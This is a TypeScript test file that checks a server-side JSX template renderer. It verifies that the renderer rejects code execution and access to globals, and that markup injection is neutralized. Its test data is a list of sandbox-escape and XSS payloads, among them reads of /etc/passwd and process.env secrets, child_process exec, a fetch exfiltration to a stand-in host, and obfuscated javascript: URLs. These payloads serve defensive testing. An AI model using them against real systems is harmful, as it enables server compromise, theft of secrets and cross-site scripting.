import { describe, it, expect } from "vitest";
import { renderJsxSource, TemplateRenderError } from "../safe-jsx-renderer";

// Classic attack payloads run against the interpreter that renders user
// templates on the server. None may execute anything.

const wrap = (body: string) => `<Html><Body>${body}</Body></Html>`;

const MUST_REJECT: Array<[string, string]> = [
  ["require()", `<Text>{require('fs').readFileSync('/etc/passwd', 'utf8')}</Text>`],
  ["dynamic import()", `<Text>{import('child_process').then(m => m.exec('ls'))}</Text>`],
  ["eval()", `<Text>{eval('1+1')}</Text>`],
  ["Function constructor", `<Text>{Function('return process.env')()}</Text>`],
  ["process.env", `<Text>{process.env.DATABASE_URL}</Text>`],
  ["process.exit", `<Text>{process.exit(1)}</Text>`],
  ["globalThis", `<Text>{globalThis.constructor.constructor('return this')()}</Text>`],
  ["global", `<Text>{global.process.env.SECRET}</Text>`],
  ["__dirname", `<Text>{__dirname}</Text>`],
  ["__filename", `<Text>{__filename}</Text>`],
  ["fetch()", `<Text>{fetch('https://example.invalid/exfil?data=secret')}</Text>`],
  ["XMLHttpRequest", `<Text>{XMLHttpRequest}</Text>`],
  ["WebSocket", `<Text>{WebSocket}</Text>`],
  ["setTimeout", `<Text>{setTimeout(() => {}, 0)}</Text>`],
  ["setInterval", `<Text>{setInterval(() => {}, 1000)}</Text>`],
  ["__proto__", `<Text>{{}.__proto__.polluted}</Text>`],
  ["constructor chain", `<Text>{"".constructor.constructor('return this')()}</Text>`],
  ["Object.prototype", `<Text>{Object.prototype.toString}</Text>`],
  ["computed member access", `<Text>{{}["constructor"]["constructor"]("return this")()}</Text>`],
  ["dangerouslySetInnerHTML", `<Section dangerouslySetInnerHTML={{ __html: '<script>alert(1)</script>' }} />`],
  ["unknown element", `<script>alert(1)</script>`],
];

const MUST_BE_INERT: Array<[string, string]> = [
  ["onClick", `<Section onClick={() => alert('xss')}>Click</Section>`],
  ["onError", `<Img src="https://example.com/x.png" onError={() => alert('xss')} />`],
  ["onLoad", `<Img src="https://example.com/x.png" onLoad={() => alert('xss')} />`],
  ["onMouseOver string", `<Section onMouseOver="alert('xss')">Hover</Section>`],
  ["javascript: link", `<Link href="javascript:alert('xss')">Click</Link>`],
  ["data:text/html link", `<Link href="data:text/html,<script>alert('xss')</script>">Click</Link>`],
  ["vbscript: link", `<Link href="vbscript:MsgBox('xss')">Click</Link>`],
  ["javascript: with entities", `<Button href="java&#x09;script:alert(1)">Go</Button>`],
  ["javascript: with newline", `<Link href={"java\nscript:alert(1)"}>Go</Link>`],
  ["javascript: with leading control char", `<Link href={"\u0001javascript:alert(1)"}>Go</Link>`],
  ["data:image/svg+xml", `<Img src="data:image/svg+xml,<svg onload=alert(1)>" />`],
  ["script in text", `<Text>{"<script>alert(1)</script>"}</Text>`],
];

describe("attack vectors: code execution and globals are rejected", () => {
  for (const [name, body] of MUST_REJECT) {
    it(`rejects ${name}`, async () => {
      await expect(renderJsxSource(wrap(body))).rejects.toThrow(TemplateRenderError);
    });
  }
});

describe("attack vectors: markup injection renders inert", () => {
  for (const [name, body] of MUST_BE_INERT) {
    it(`neutralizes ${name}`, async () => {
      let html = "";
      try {
        html = await renderJsxSource(wrap(body));
      } catch (err) {
        expect(err).toBeInstanceOf(TemplateRenderError);
        return;
      }
      const lower = html.toLowerCase();
      expect(lower).not.toMatch(/<script/);
      expect(lower).not.toMatch(/\son[a-z]+\s*=/);
      for (const [, url] of lower.matchAll(/(?:href|src)\s*=\s*"([^"]*)"/g)) {
        // what the browser will read: no tabs, newlines or control characters
        // eslint-disable-next-line no-control-regex
        const plain = url.replace(/&#x?[0-9a-f]+;/g, "").replace(/[\u0000-\u0020]+/g, "");
        expect(plain).not.toMatch(/^(javascript|vbscript|data):/);
      }
    });
  }
});

describe("allowed URLs keep working", () => {
  it("keeps https, mailto, tel, relative and image data URLs", async () => {
    const html = await renderJsxSource(wrap(`
      <Link href="https://example.com/a?b=1">a</Link>
      <Link href="mailto:hi@example.com">b</Link>
      <Link href="tel:+34900000000">c</Link>
      <Link href="/unsubscribe">d</Link>
      <Img src="data:image/png;base64,iVBORw0KGgo=" alt="" />`));
    for (const url of ["https://example.com/a?b=1", "mailto:hi@example.com", "tel:+34900000000", "/unsubscribe", "data:image/png;base64,iVBORw0KGgo="]) {
      expect(html).toContain(url.replace(/&/g, "&amp;"));
    }
  });
});
